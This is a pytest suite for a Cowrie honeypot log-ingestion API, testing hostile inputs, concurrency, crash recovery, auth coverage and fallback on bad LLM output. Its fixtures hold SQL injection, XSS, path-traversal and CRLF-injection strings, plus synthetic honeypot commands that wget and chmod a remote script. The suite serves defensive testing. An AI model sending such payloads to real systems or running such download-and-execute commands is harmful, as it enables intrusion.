"""Phase F backend hard-verification suite (Checks 3, 4, 5, 7, 8).

Never calls real external LLM/API endpoints. Tests hostile OpenAPI inputs,
20-thread concurrency, subprocess crash recovery, full OpenAPI auth coverage,
and 8 LLM failure modes.
"""

from __future__ import annotations

import importlib
import json
import logging
import os
import socket
import sqlite3
import subprocess
import sys
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest
import requests
from fastapi.testclient import TestClient

from app.ingest_cowrie import parse_text
from app.llm_guard import LLMBudgetGuard, OpenAIChat, build_context, generate_report
from app.pipeline import run_pipeline
from app.sessions import build_sessions
from tests.synthetic import dataset

ROOT = Path(__file__).resolve().parent.parent


def _fresh_client(tmp_path: Path, monkeypatch, *, token: str | None = None) -> TestClient:
    monkeypatch.setenv("TL_DB", str(tmp_path / "hard.db"))
    monkeypatch.setenv("TL_ENRICH_DB", str(tmp_path / "hard_enrich.db"))
    monkeypatch.setenv("TL_LLM_CACHE_DB", str(tmp_path / "hard_llm.db"))
    monkeypatch.setenv("TL_LLM_PROVIDER", "none")
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.delenv("GEMINI_API_KEY", raising=False)
    monkeypatch.delenv("ABUSEIPDB_API_KEY", raising=False)
    if token is None:
        monkeypatch.delenv("TL_API_TOKEN", raising=False)
    else:
        monkeypatch.setenv("TL_API_TOKEN", token)

    import app.main as main_mod

    importlib.reload(main_mod)
    return TestClient(main_mod.app)


def _assert_clean_error_shape(resp, allowed_statuses: set[int]) -> None:
    assert resp.status_code < 500, f"Unexpected 5xx ({resp.status_code}): {resp.text[:300]}"
    assert "Traceback" not in resp.text
    assert resp.status_code in allowed_statuses, (
        f"Unexpected status {resp.status_code}: {resp.text}"
    )
    if resp.status_code >= 400:
        data = resp.json()
        assert set(["error", "message", "request_id"]).issubset(data.keys()), data
        assert data["request_id"]


def test_check3_hostile_inputs_across_openapi_routes(tmp_path: Path, monkeypatch) -> None:
    client = _fresh_client(tmp_path, monkeypatch)
    schema = client.app.openapi()
    assert len(schema["paths"]) >= 12

    # Seed one demo batch so valid incident & event routes exist alongside invalid ones
    assert client.post("/demo/load-synthetic").status_code == 200
    incs = client.get("/incidents").json()
    inc_id = incs[0]["id"]

    # 1. 10 MB body (> MAX_INGEST_BYTES=5MB) on /ingest/cowrie
    ten_mb = b'{"eventid":"cowrie.session.connect"}\n' * 290_000  # > 10 MiB
    assert len(ten_mb) > 10 * 1024 * 1024
    r_10mb = client.post("/ingest/cowrie", content=ten_mb)
    _assert_clean_error_shape(r_10mb, {413})

    # 2. 200,000 short lines (< 5 MB total) must not crash or 5xx
    two_hundred_k = b"{}\n" * 200_000  # 600 KB, 200k lines
    r_200k = client.post("/ingest/cowrie", content=two_hundred_k)
    assert r_200k.status_code == 200
    assert r_200k.json()["malformed_lines"] == 200_000

    # 3. Invalid UTF-8 raw bytes
    r_utf8 = client.post("/ingest/cowrie", content=b"\xff\xfe\xfd\x80\n")
    _assert_clean_error_shape(r_utf8, {200, 400, 422})
    r_rev_utf8 = client.post(
        f"/incidents/{inc_id}/review",
        content=b"\xff\xfe",
        headers={"Content-Type": "application/json"},
    )
    _assert_clean_error_shape(r_rev_utf8, {400, 422})

    # 4. Null bytes & control chars across query, path, and body
    r_null_body = client.post("/ingest/cowrie", content=b'{"eventid":"x"}\x00\n')
    _assert_clean_error_shape(r_null_body, {200, 400, 422})
    _assert_clean_error_shape(client.post("/ingest/cowrie?sensor_id=s%001", content="{}"), {422})
    _assert_clean_error_shape(client.get("/incidents/INC%00BAD"), {404, 422})
    _assert_clean_error_shape(client.get("/events/EVT%00BAD"), {404, 422})
    _assert_clean_error_shape(
        client.post(f"/incidents/{inc_id}/review", json={"decision": "monitor", "note": "bad\x00"}),
        {422},
    )

    # 5. Deeply nested JSON (depth 200) -> no RecursionError / 500
    nested = '{"a":' * 200 + "1" + "}" * 200
    _assert_clean_error_shape(client.post("/ingest/cowrie", content=nested), {200, 400, 422})
    _assert_clean_error_shape(
        client.post(
            f"/incidents/{inc_id}/review",
            content=nested,
            headers={"Content-Type": "application/json"},
        ),
        {400, 422},
    )

    # 6. 100k-character username/command & 100k review note
    huge_event = json.dumps(
        {
            "eventid": "cowrie.command.input",
            "session": "s-100k",
            "src_ip": "192.0.2.77",
            "timestamp": "2026-01-20T10:00:00Z",
            "username": "u" * 100_000,
            "input": "c" * 100_000,
        }
    )
    r_100k = client.post("/ingest/cowrie", content=huge_event)
    _assert_clean_error_shape(r_100k, {200, 413, 422})
    _assert_clean_error_shape(
        client.post(
            f"/incidents/{inc_id}/review",
            json={"decision": "dismiss", "note": "N" * 100_000},
        ),
        {422},
    )

    # 7. SQL injection & XSS strings on path/query/body
    sql_str = "' OR 1=1 --; DROP TABLE events; --"
    xss_str = "<img src=x onerror=alert(1)>"
    _assert_clean_error_shape(client.get(f"/incidents/{sql_str}"), {404, 422})
    _assert_clean_error_shape(client.get(f"/events/{sql_str}"), {404, 422})
    r_sql_note = client.post(
        f"/incidents/{inc_id}/review",
        json={"decision": "monitor", "note": f"{sql_str} {xss_str}"},
    )
    assert r_sql_note.status_code == 200
    assert client.get("/overview").json()["events_count"] > 0

    # 8. Path-traversal IDs
    for bad_id in ("../../etc/passwd", "..%2F..%2Fetc%2Fpasswd", ".\\..\\win.ini"):
        _assert_clean_error_shape(client.get(f"/incidents/{bad_id}"), {404, 422})
        _assert_clean_error_shape(client.get(f"/events/{bad_id}"), {404, 422})

    # 9. CRLF in sensor_id
    _assert_clean_error_shape(
        client.post("/ingest/cowrie?sensor_id=s1%0d%0aX-Test:1", content="{}"), {422}
    )

    # 10. Negative & huge limit values
    for bad_limit in (-1, 0, 999999999999999):
        _assert_clean_error_shape(client.get(f"/ingest/rejections?limit={bad_limit}"), {422})


def test_check4_20_thread_concurrency_and_idempotency(tmp_path: Path, monkeypatch) -> None:
    client = _fresh_client(tmp_path, monkeypatch)

    batches = [
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "session": f"conc-{i}",
                "src_ip": f"198.51.100.{10 + (i % 50)}",
                "timestamp": f"2026-01-25T10:{i:02d}:00Z",
                "input": f"wget http://198.51.100.10/p{i}.sh && chmod +x p{i}.sh",
            }
        )
        for i in range(10)
    ]

    def _write_worker(idx: int) -> dict:
        resp = client.post(f"/ingest/cowrie?sensor_id=worker-{idx}", content=batches[idx])
        assert resp.status_code == 200, resp.text
        return resp.json()

    def _read_worker(_idx: int) -> int:
        r1 = client.get("/overview")
        r2 = client.get("/incidents")
        assert r1.status_code == 200 and r2.status_code == 200
        return r1.json()["events_count"]

    with ThreadPoolExecutor(max_workers=20) as pool:
        write_futs = [pool.submit(_write_worker, i) for i in range(10)]
        read_futs = [pool.submit(_read_worker, i) for i in range(10)]
        write_res = [f.result() for f in write_futs]
        read_res = [f.result() for f in read_futs]

    assert all(r["new_events"] == 1 for r in write_res)
    assert all(isinstance(n, int) for n in read_res)
    assert client.get("/overview").json()["events_count"] == 10

    # Re-ingest all 10 concurrently -> zero new events added
    with ThreadPoolExecutor(max_workers=10) as pool:
        re_res = [f.result() for f in [pool.submit(_write_worker, i) for i in range(10)]]
    assert all(r["new_events"] == 0 and r["duplicate_events"] == 1 for r in re_res)
    assert client.get("/overview").json()["events_count"] == 10


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def test_check5_subprocess_crash_safety_and_integrity(tmp_path: Path) -> None:
    db_file = tmp_path / "crash.db"
    env = os.environ.copy()
    env["TL_DB"] = str(db_file)
    env["TL_ENRICH_DB"] = str(tmp_path / "crash_enrich.db")
    env["TL_LLM_CACHE_DB"] = str(tmp_path / "crash_llm.db")
    env["TL_LLM_PROVIDER"] = "none"
    env.pop("TL_API_TOKEN", None)

    port = _free_port()
    base_url = f"http://127.0.0.1:{port}"
    proc = subprocess.Popen(
        [
            sys.executable,
            "-m",
            "uvicorn",
            "app.main:app",
            "--host",
            "127.0.0.1",
            "--port",
            str(port),
        ],
        cwd=ROOT,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    all_lines = dataset().splitlines()
    try:
        for _ in range(40):
            try:
                with urllib.request.urlopen(f"{base_url}/healthz", timeout=1) as resp:
                    if resp.status == 200:
                        break
            except Exception:
                time.sleep(0.15)
        else:
            pytest.fail("Uvicorn failed to start for crash test")

        # Send half the events cleanly, then start an ingest thread and hard-kill mid-flight
        chunk1 = "\n".join(all_lines[:20]).encode("utf-8")
        req = urllib.request.Request(
            f"{base_url}/ingest/cowrie",
            data=chunk1,
            method="POST",
            headers={"Content-Type": "application/x-ndjson"},
        )
        with urllib.request.urlopen(req, timeout=5) as r:
            assert r.status == 200

        def _bg_ingest() -> None:
            for line in all_lines[20:]:
                try:
                    rq = urllib.request.Request(
                        f"{base_url}/ingest/cowrie",
                        data=line.encode("utf-8"),
                        method="POST",
                        headers={"Content-Type": "application/x-ndjson"},
                    )
                    urllib.request.urlopen(rq, timeout=2).read()
                except Exception:
                    break

        t_exc = ThreadPoolExecutor(max_workers=1)
        fut = t_exc.submit(_bg_ingest)
        time.sleep(0.05)
        proc.kill()  # Hard kill mid-ingest
        proc.wait(timeout=5)
        fut.result(timeout=5)
        t_exc.shutdown(wait=True)
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=5)

    # Give Windows a brief moment to release killed-process WAL/SHM handles, then verify integrity
    time.sleep(0.4)
    conn = sqlite3.connect(db_file, timeout=10)
    try:
        integrity = conn.execute("PRAGMA integrity_check").fetchone()[0]
        assert str(integrity).lower() == "ok"
        ev_cnt = conn.execute("SELECT COUNT(*) FROM events").fetchone()[0]
        raw_cnt = conn.execute("SELECT COUNT(*) FROM raw_events").fetchone()[0]
        assert ev_cnt == raw_cnt
        assert ev_cnt >= 20
    finally:
        conn.close()

    # Restart server on same DB and replay all lines -> zero duplicates, exact total count
    port2 = _free_port()
    base_url2 = f"http://127.0.0.1:{port2}"
    proc2 = subprocess.Popen(
        [
            sys.executable,
            "-m",
            "uvicorn",
            "app.main:app",
            "--host",
            "127.0.0.1",
            "--port",
            str(port2),
        ],
        cwd=ROOT,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        for _ in range(40):
            try:
                with urllib.request.urlopen(f"{base_url2}/healthz", timeout=1) as resp:
                    if resp.status == 200:
                        break
            except Exception:
                time.sleep(0.15)
        rq_full = urllib.request.Request(
            f"{base_url2}/ingest/cowrie",
            data="\n".join(all_lines).encode("utf-8"),
            method="POST",
            headers={"Content-Type": "application/x-ndjson"},
        )
        with urllib.request.urlopen(rq_full, timeout=5) as r:
            summary = json.loads(r.read().decode("utf-8"))
        with urllib.request.urlopen(f"{base_url2}/overview", timeout=5) as r_ov:
            ov = json.loads(r_ov.read().decode("utf-8"))
        assert ov["events_count"] == len(parse_text(dataset()))
        assert summary["new_events"] + summary["duplicate_events"] == len(parse_text(dataset()))
    finally:
        proc2.kill()
        proc2.wait(timeout=5)


def test_check7_full_openapi_auth_coverage(tmp_path: Path, monkeypatch) -> None:
    token = "hard-verify-token-99"
    client = _fresh_client(tmp_path, monkeypatch, token=token)
    assert (
        client.post(
            "/demo/load-synthetic", headers={"Authorization": f"Bearer {token}"}
        ).status_code
        == 200
    )
    incs = client.get("/incidents", headers={"Authorization": f"Bearer {token}"}).json()
    sample_inc = incs[0]["id"]
    sample_ev = client.get(
        f"/incidents/{sample_inc}/timeline", headers={"Authorization": f"Bearer {token}"}
    ).json()["events"][0]["event_id"]

    schema = client.app.openapi()
    bad_headers = [
        {},
        {"Authorization": ""},
        {"Authorization": "Bearer wrong-token"},
        {"Authorization": f"Basic {token}"},
        {"Authorization": token},
    ]

    for path_tpl, methods in schema["paths"].items():
        concrete = path_tpl.replace("{inc_id}", sample_inc).replace("{event_id}", sample_ev)
        for method in methods:
            if path_tpl == "/healthz":
                resp = client.request(method.upper(), concrete)
                assert resp.status_code == 200
                continue
            for hdr in bad_headers:
                kwargs: dict = {"headers": hdr}
                if method.lower() == "post" and "review" in path_tpl:
                    kwargs["json"] = {"decision": "monitor", "note": "test"}
                elif method.lower() == "post" and "ingest" in path_tpl:
                    kwargs["content"] = "{}"
                r = client.request(method.upper(), concrete, **kwargs)
                assert r.status_code == 401, (
                    f"{method.upper()} {concrete} allowed {hdr}: {r.status_code}"
                )
                body = r.json()
                assert set(["error", "message", "request_id"]).issubset(body.keys())

            # With valid token: never 401
            ok_kwargs: dict = {"headers": {"Authorization": f"Bearer {token}"}}
            if method.lower() == "post" and "review" in path_tpl:
                ok_kwargs["json"] = {"decision": "monitor", "note": "ok"}
            elif method.lower() == "post" and "ingest" in path_tpl:
                ok_kwargs["content"] = ""
            r_ok = client.request(method.upper(), concrete, **ok_kwargs)
            assert r_ok.status_code != 401, f"{method.upper()} {concrete} rejected valid token!"


def test_check8_all_llm_failure_modes_and_secret_hygiene(
    tmp_path: Path, monkeypatch, caplog: pytest.LogCaptureFixture
) -> None:
    events = parse_text(dataset())
    baseline = run_pipeline(events, llm=None)

    class _ModeLLM:
        def __init__(self, fn):
            self.fn = fn
            self.model = "fake-adv"

        def complete(self, system: str, user: str) -> str:
            return self.fn(user)

    cid = baseline[0]["id"]
    ev_id = baseline[0]["rule_hits"][0]["evidence_ids"][0]
    secret_key = "sk-FakeSecretKeyShouldNeverLog9999"

    failure_payloads = [
        ("invalid_json", lambda _u: "{not valid json"),
        ("empty_reply", lambda _u: ""),
        (
            "huge_reply",
            lambda _u: json.dumps(
                {
                    "campaign_id": cid,
                    "summary": "X" * 12000,
                    "findings": [{"statement": "s", "evidence_ids": [ev_id]}],
                }
            ),
        ),
        (
            "invented_ip",
            lambda _u: json.dumps(
                {
                    "campaign_id": cid,
                    "summary": "Attacker 8.8.4.4 spotted",
                    "findings": [{"statement": "x", "evidence_ids": [ev_id]}],
                }
            ),
        ),
        (
            "invented_sha",
            lambda _u: json.dumps(
                {
                    "campaign_id": cid,
                    "summary": "SHA " + ("f" * 64),
                    "findings": [{"statement": "x", "evidence_ids": [ev_id]}],
                }
            ),
        ),
        (
            "invented_attck",
            lambda _u: json.dumps(
                {
                    "campaign_id": cid,
                    "summary": "Uses T1486 ransomware",
                    "findings": [{"statement": "x", "evidence_ids": [ev_id]}],
                }
            ),
        ),
        (
            "invented_ev_id",
            lambda _u: json.dumps(
                {
                    "campaign_id": cid,
                    "summary": "Ok",
                    "findings": [{"statement": "x", "evidence_ids": ["EVT-nonexistent"]}],
                }
            ),
        ),
    ]

    with caplog.at_level(logging.DEBUG):
        for name, fn in failure_payloads:
            out = run_pipeline(events, llm=_ModeLLM(fn))
            for idx, inc in enumerate(out):
                assert inc["report"]["mode"] == "deterministic_fallback", (
                    f"{name} did not fall back"
                )
                assert json.dumps(inc["risk"], sort_keys=True) == json.dumps(
                    baseline[idx]["risk"], sort_keys=True
                )
                assert json.dumps(inc["rule_hits"], sort_keys=True) == json.dumps(
                    baseline[idx]["rule_hits"], sort_keys=True
                )
                assert inc["flags"] == baseline[idx]["flags"]

    # Simulated HTTP Timeout, 429, 500 via OpenAIChat (no network calls)
    sessions = build_sessions(events[:4])
    ctx = build_context(cid, sessions, [], [], [])
    client = OpenAIChat("fake", secret_key)

    def _raise_timeout(*_a, **_kw):
        raise requests.Timeout("simulated timeout")

    monkeypatch.setattr("app.llm_guard.requests.post", _raise_timeout)
    r_to = generate_report(ctx, client)
    assert r_to["mode"] == "deterministic_fallback"
    assert secret_key not in json.dumps(r_to)

    for status_code in (429, 500):

        class _ErrResp:
            def __init__(self, code: int):
                self.status_code = code
                self.text = "error"

            def raise_for_status(self):
                raise requests.HTTPError(f"{self.status_code} Error", response=self)

        monkeypatch.setattr(
            "app.llm_guard.requests.post", lambda *_a, _c=status_code, **_kw: _ErrResp(_c)
        )
        r_http = generate_report(ctx, client)
        assert r_http["mode"] == "deterministic_fallback"
        assert secret_key not in json.dumps(r_http)

    # Budget exceeded fallback
    guard = LLMBudgetGuard(str(tmp_path / "b.db"), max_daily_requests=0, max_daily_tokens=0)
    r_bud = generate_report(ctx, client, guard=guard)
    assert r_bud["mode"] == "deterministic_fallback"
    assert r_bud["reason"] == "budget_exceeded"
    assert secret_key not in caplog.text
